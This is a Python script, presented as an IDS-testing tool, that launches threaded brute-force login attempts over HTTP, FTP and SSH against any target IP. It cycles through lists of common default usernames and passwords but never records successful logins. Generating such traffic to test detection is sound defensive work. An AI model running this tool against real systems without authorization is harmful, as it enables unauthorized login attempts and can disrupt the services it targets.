#!/usr/bin/env python3
"""
Brute Force Attack Tool for IDS Testing
Supports: SSH, HTTP Login, FTP
"""

import requests
import argparse
import threading
import time
import random
from concurrent.futures import ThreadPoolExecutor
from itertools import cycle

class BruteForceAttack:
    def __init__(self, target, port=80, attack_type='http'):
        self.target = target
        self.port = port
        self.attack_type = attack_type
        self.total_attempts = 0
        self.lock = threading.Lock()
        
        # Common username/password lists
        self.usernames = [
            'admin', 'root', 'user', 'test', 'administrator',
            'guest', 'postgres', 'mysql', 'oracle', 'tomcat',
            'jenkins', 'webadmin', 'webmaster', 'support'
        ]
        
        self.passwords = [
            'password', '123456', 'admin', 'root', '12345678',
            'password123', 'admin123', 'letmein', 'welcome',
            'monkey', '1234567890', 'qwerty', 'abc123',
            'password1', 'admin1', 'test123', 'pass123'
        ]
    
    def http_bruteforce(self, duration=30, threads=10):
        """HTTP Login brute force"""
        print(f"\n[*] HTTP Login Brute Force Attack")
        print(f"[*] Target: http://{self.target}:{self.port}/login.php")
        print(f"[*] Duration: {duration}s")
        print(f"[*] Threads: {threads}")
        print("=" * 60)
        
        start_time = time.time()
        
        def attempt_login():
            while time.time() - start_time < duration:
                username = random.choice(self.usernames)
                password = random.choice(self.passwords)
                
                try:
                    # Try login
                    url = f"http://{self.target}:{self.port}/login.php"
                    data = {
                        'username': username,
                        'password': password,
                        'submit': 'Login'
                    }
                    
                    response = requests.post(url, data=data, timeout=2)
                    
                    with self.lock:
                        self.total_attempts += 1
                    
                    # Random delay to simulate real brute force
                    time.sleep(random.uniform(0.1, 0.5))
                    
                except requests.exceptions.RequestException:
                    pass
                except Exception:
                    pass
        
        # Start threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(attempt_login) for _ in range(threads)]
            
            # Wait for completion
            for future in futures:
                future.result()
        
        elapsed = time.time() - start_time
        print(f"\n[✓] HTTP Brute Force completed")
        print(f"    Attempts: {self.total_attempts}")
        print(f"    Time: {elapsed:.1f}s")
        print(f"    Rate: {self.total_attempts/elapsed:.1f} attempts/s")
    
    def ssh_bruteforce(self, duration=30, threads=10):
        """SSH Brute Force (connection attempts)"""
        print(f"\n[*] SSH Brute Force Attack")
        print(f"[*] Target: {self.target}:{self.port}")
        print(f"[*] Duration: {duration}s")
        print(f"[*] Threads: {threads}")
        print("=" * 60)
        
        import socket
        start_time = time.time()
        
        def attempt_ssh():
            while time.time() - start_time < duration:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(2)
                    sock.connect((self.target, self.port))
                    
                    # Try to receive SSH banner
                    banner = sock.recv(1024)
                    
                    # Send fake SSH client banner
                    sock.send(b"SSH-2.0-OpenSSH_8.2\r\n")
                    
                    with self.lock:
                        self.total_attempts += 1
                    
                    sock.close()
                    time.sleep(random.uniform(0.5, 1.5))
                    
                except Exception:
                    pass
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(attempt_ssh) for _ in range(threads)]
            for future in futures:
                future.result()
        
        elapsed = time.time() - start_time
        print(f"\n[✓] SSH Brute Force completed")
        print(f"    Attempts: {self.total_attempts}")
        print(f"    Time: {elapsed:.1f}s")
        print(f"    Rate: {self.total_attempts/elapsed:.1f} attempts/s")
    
    def ftp_bruteforce(self, duration=30, threads=10):
        """FTP Brute Force (connection attempts)"""
        print(f"\n[*] FTP Brute Force Attack")
        print(f"[*] Target: {self.target}:{self.port}")
        print(f"[*] Duration: {duration}s")
        print(f"[*] Threads: {threads}")
        print("=" * 60)
        
        import socket
        start_time = time.time()
        
        def attempt_ftp():
            while time.time() - start_time < duration:
                username = random.choice(self.usernames)
                password = random.choice(self.passwords)
                
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(2)
                    sock.connect((self.target, self.port))
                    
                    # Receive FTP banner
                    sock.recv(1024)
                    
                    # Send USER command
                    sock.send(f"USER {username}\r\n".encode())
                    sock.recv(1024)
                    
                    # Send PASS command
                    sock.send(f"PASS {password}\r\n".encode())
                    sock.recv(1024)
                    
                    with self.lock:
                        self.total_attempts += 1
                    
                    sock.close()
                    time.sleep(random.uniform(0.5, 1.5))
                    
                except Exception:
                    pass
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(attempt_ftp) for _ in range(threads)]
            for future in futures:
                future.result()
        
        elapsed = time.time() - start_time
        print(f"\n[✓] FTP Brute Force completed")
        print(f"    Attempts: {self.total_attempts}")
        print(f"    Time: {elapsed:.1f}s")
        print(f"    Rate: {self.total_attempts/elapsed:.1f} attempts/s")

def main():
    banner = """
╔══════════════════════════════════════════════════════════╗
║            BRUTE FORCE ATTACK TOOL                       ║
╚══════════════════════════════════════════════════════════╝
"""
    print(banner)
    print("[!] WARNING: Use only for authorized testing")
    
    parser = argparse.ArgumentParser(description='Brute Force Attack Tool')
    parser.add_argument('target', help='Target IP address')
    parser.add_argument('-p', '--port', type=int, default=80, help='Target port (default: 80)')
    parser.add_argument('-t', '--type', choices=['http', 'ssh', 'ftp'], default='http',
                       help='Attack type (default: http)')
    parser.add_argument('-d', '--duration', type=int, default=30,
                       help='Attack duration in seconds (default: 30)')
    parser.add_argument('--threads', type=int, default=15,
                       help='Number of threads (default: 15)')
    
    args = parser.parse_args()
    
    print(f"[*] Target: {args.target}:{args.port}")
    print(f"[*] Type: {args.type.upper()}")
    print(f"[*] Duration: {args.duration}s\n")
    
    attacker = BruteForceAttack(args.target, args.port, args.type)
    
    if args.type == 'http':
        attacker.http_bruteforce(duration=args.duration, threads=args.threads)
    elif args.type == 'ssh':
        attacker.ssh_bruteforce(duration=args.duration, threads=args.threads)
    elif args.type == 'ftp':
        attacker.ftp_bruteforce(duration=args.duration, threads=args.threads)

if __name__ == '__main__':
    main()
